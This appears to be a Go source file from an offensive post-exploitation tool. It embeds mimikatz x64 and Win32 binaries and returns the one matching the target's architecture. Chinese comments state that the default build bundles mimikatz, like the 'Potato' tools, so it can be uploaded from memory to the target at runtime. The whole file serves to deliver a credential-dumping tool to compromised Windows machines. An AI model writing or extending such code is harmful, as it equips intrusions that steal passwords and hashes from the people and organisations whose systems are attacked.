//go:build !nomimikatz

package collect

import (
	_ "embed"
	"strings"
)

// 默认构建把 mimikatz 编进主程序（与Potato 工具同一思路），运行时从内存上传到目标。
// 32 位目标用 Win32 版，其余用 x64 版。来源/许可见 assets/README.txt。
//
//go:embed assets/mimikatz_x64.exe
var mimikatzX64 []byte

//go:embed assets/mimikatz_win32.exe
var mimikatzWin32 []byte

// BundledMimikatz 返回内置 mimikatz；-tags nomimikatz 构建时返回 nil。
func BundledMimikatz(arch string) []byte {
	if strings.Contains(strings.ToLower(arch), "64") {
		return mimikatzX64
	}
	return mimikatzWin32
}
